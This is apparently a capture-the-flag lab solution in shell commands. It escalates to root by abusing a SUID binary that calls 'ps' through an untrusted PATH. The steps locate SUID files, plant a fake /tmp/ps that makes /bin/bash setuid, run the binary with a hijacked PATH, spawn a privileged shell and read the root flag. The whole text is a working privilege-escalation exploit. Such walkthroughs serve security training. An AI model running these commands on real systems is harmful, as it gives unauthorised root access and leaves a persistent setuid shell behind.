# Solution — Lab 07
find / -perm -4000 -type f 2>/dev/null      # /usr/local/bin/checkproc
strings /usr/local/bin/checkproc            # "ps -ef"
printf '#!/bin/bash\nchmod 4755 /bin/bash\n' > /tmp/ps; chmod +x /tmp/ps
export PATH=/tmp:$PATH; checkproc
/bin/bash -p ; cat /root/flag.txt           # NEXIS{suid_path_h1j4ck_pwn}
